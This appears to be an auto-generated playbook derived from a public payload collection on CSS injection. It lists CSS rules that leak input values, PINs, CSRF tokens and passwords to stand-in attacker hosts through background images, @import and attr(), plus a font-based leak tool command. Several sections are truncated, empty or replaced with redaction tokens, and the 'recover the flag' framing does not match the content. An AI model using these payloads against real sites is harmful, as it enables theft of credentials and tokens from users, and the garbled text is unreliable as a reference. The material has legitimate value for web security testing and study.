# CSS Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E88897D453DD32C`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CSS Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CSS%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology CSS Selectors CSS Import at-rule CSS Conditionals CSS Font-face at-rule Attribute Extraction via attr() Ligatures Labs References

## Concept

Tools Methodology CSS Selectors CSS Import at-rule CSS Conditionals CSS Font-face at-rule Attribute Extraction via attr() Ligatures Labs References

## Objective

Reproduce the documented solution for CSS Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exfiltration via Background Image
- Exfiltration via Background Image (command 2)
- Exfiltration via Background Image (command 3)
- CSS Import at-rule

## Tools

strings, docker

## Phases

### exfiltration: Exfiltration via Background Image

When a selector matches, the browser attempts to load the background image from a URL controlled by the attacker, thereby leaking the character. Tips: Hidden Inputs: You cannot apply a background image directly to a hidden input field. Instead, use a sibling selector (+ or ~) to style a visible element that appears after the hidden input. Has Selector: The :has() pseudo-class allows styling a parent element based on its children. Concurrency: Use both prefix and suffix selectors to speed up the

Documented artifact:
input[value^="TOKEN_012"] {
  background-image: url(http://attacker.example.com/?prefix=TOKEN_012);
}

### exfiltration: Exfiltration via Background Image (command 2)

When a selector matches, the browser attempts to load the background image from a URL controlled by the attacker, thereby leaking the character. Tips: Hidden Inputs: You cannot apply a background image directly to a hidden input field. Instead, use a sibling selector (+ or ~) to style a visible element that appears after the hidden input. Has Selector: The :has() pseudo-class allows styling a parent element based on its children. Concurrency: Use both prefix and suffix selectors to speed up the

Documented artifact:
input[name="pin"][value="1234"] {
  background: url(https://[ATTACKER.DOMAIN.TLD]/log?pin=1234);
}

### exfiltration: Exfiltration via Background Image (command 3)

When a selector matches, the browser attempts to load the background image from a URL controlled by the attacker, thereby leaking the character. Tips: Hidden Inputs: You cannot apply a background image directly to a hidden input field. Instead, use a sibling selector (+ or ~) to style a visible element that appears after the hidden input. Has Selector: The :has() pseudo-class allows styling a parent element based on its children. Concurrency: Use both prefix and suffix selectors to speed up the

Documented artifact:
input[name="csrf-token"][value^="a"] + input {
  background: url(https://[ATTACKER.DOMAIN.TLD]/?q=a)
}

### analysis: CSS Import at-rule

This technique is known as Blind CSS Exfiltration. It relies on importing external stylesheets to trigger callbacks. Frames do not always need to be reloaded to reevaluate CSS. The @import rule allows for latency; the browser will process the import and apply the new styles.

Documented artifact:
@import url(http://[ATTACKER.DOMAIN.TLD]/staging?len=32);
@import'//[ATTACKER.DOMAIN.TLD]'

### exfiltration: Inline Style Exfiltration

This advanced technique leverages CSS conditionals (like if()) and variables to perform logic directly within a style attribute. Example: Stealing a data-uid attribute if it matches a value between 1 and 10.

Documented artifact:

### analysis: CSS Font-face at-rule

The @font-face CSS at-rule specifies a custom font with which to display text; the font can be loaded from either a remote server or a locally-installed font on the user's own computer. - Mozilla The unicode-range property allows specific fonts to be used for specific characters. We can abuse this to detect if a specific character is present on the page. If the character "A" is present, the browser attempts to load the font from /?A. If "C" is not present, that request is never made. Limitations

Documented artifact:

@font-<REDACTED_FLAG>
@font-<REDACTED_FLAG>
@font-<REDACTED_FLAG>
#sensitive-<REDACTED_FLAG>

AB

### exfiltration: Attribute Extraction via attr()

The CSS attr() function allows CSS to retrieve the value of an attribute of the selected element. With recent updates (see Advanced attr()), this function can be used to extract input's value. Target HTML: index.css (hosted by attacker): When image-set() is used with attr(), the browser may attempt to interpret the attribute value as a URL. If the stylesheet is cross-domain, the relative URL is resolved against the stylesheet's origin, not the page's origin. Resulting request on attacker's serve

Documented artifact:

### exfiltration: Attribute Extraction via attr() (command 2)

The CSS attr() function allows CSS to retrieve the value of an attribute of the selected element. With recent updates (see Advanced attr()), this function can be used to extract input's value. Target HTML: index.css (hosted by attacker): When image-set() is used with attr(), the browser may attempt to interpret the attribute value as a URL. If the stylesheet is cross-domain, the relative URL is resolved against the stylesheet's origin, not the page's origin. Resulting request on attacker's serve

Documented artifact:
input[name="password"] {
  background: image-set(attr(value))
}

### exfiltration: Attribute Extraction via attr() (command 3)

The CSS attr() function allows CSS to retrieve the value of an attribute of the selected element. With recent updates (see Advanced attr()), this function can be used to extract input's value. Target HTML: index.css (hosted by attacker): When image-set() is used with attr(), the browser may attempt to interpret the attribute value as a URL. If the stylesheet is cross-domain, the relative URL is resolved against the stylesheet's origin, not the page's origin. Resulting request on attacker's serve

```bash
{target_ip} - - [15/Feb/2026 16:33:21] "GET /supersecret HTTP/1.1" 404 -
```

### analysis: Ligatures

This technique exploits custom fonts and ligatures. A ligature combines multiple characters into a single glyph. By creating a custom font where specific character sequences (e.g., specific text content) produce a ligature with a huge width, we can detect the change in layout. 1. Create a custom font with ligatures for target strings. 2. Use media queries or scrollbars to detect if the rendered width of the element has changed. Payload example using fontleak with a custom selector, parent elemen

```bash
docker run -it --rm -p 4242:4242 -e BASE_URL=http://localhost:4242 ghcr.io/adrgs/fontleak:latest
```

### analysis: Ligatures (command 2)

This technique exploits custom fonts and ligatures. A ligature combines multiple characters into a single glyph. By creating a custom font where specific character sequences (e.g., specific text content) produce a ligature with a huge width, we can detect the change in layout. 1. Create a custom font with ligatures for target strings. 2. Use media queries or scrollbars to detect if the rendered width of the element has changed. Payload example using fontleak with a custom selector, parent elemen

Documented artifact:
@import url("http://localhost:4242/?selector=.secret&parent=head&alphabet=abcdef0123456789");

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CSS Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CSS%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
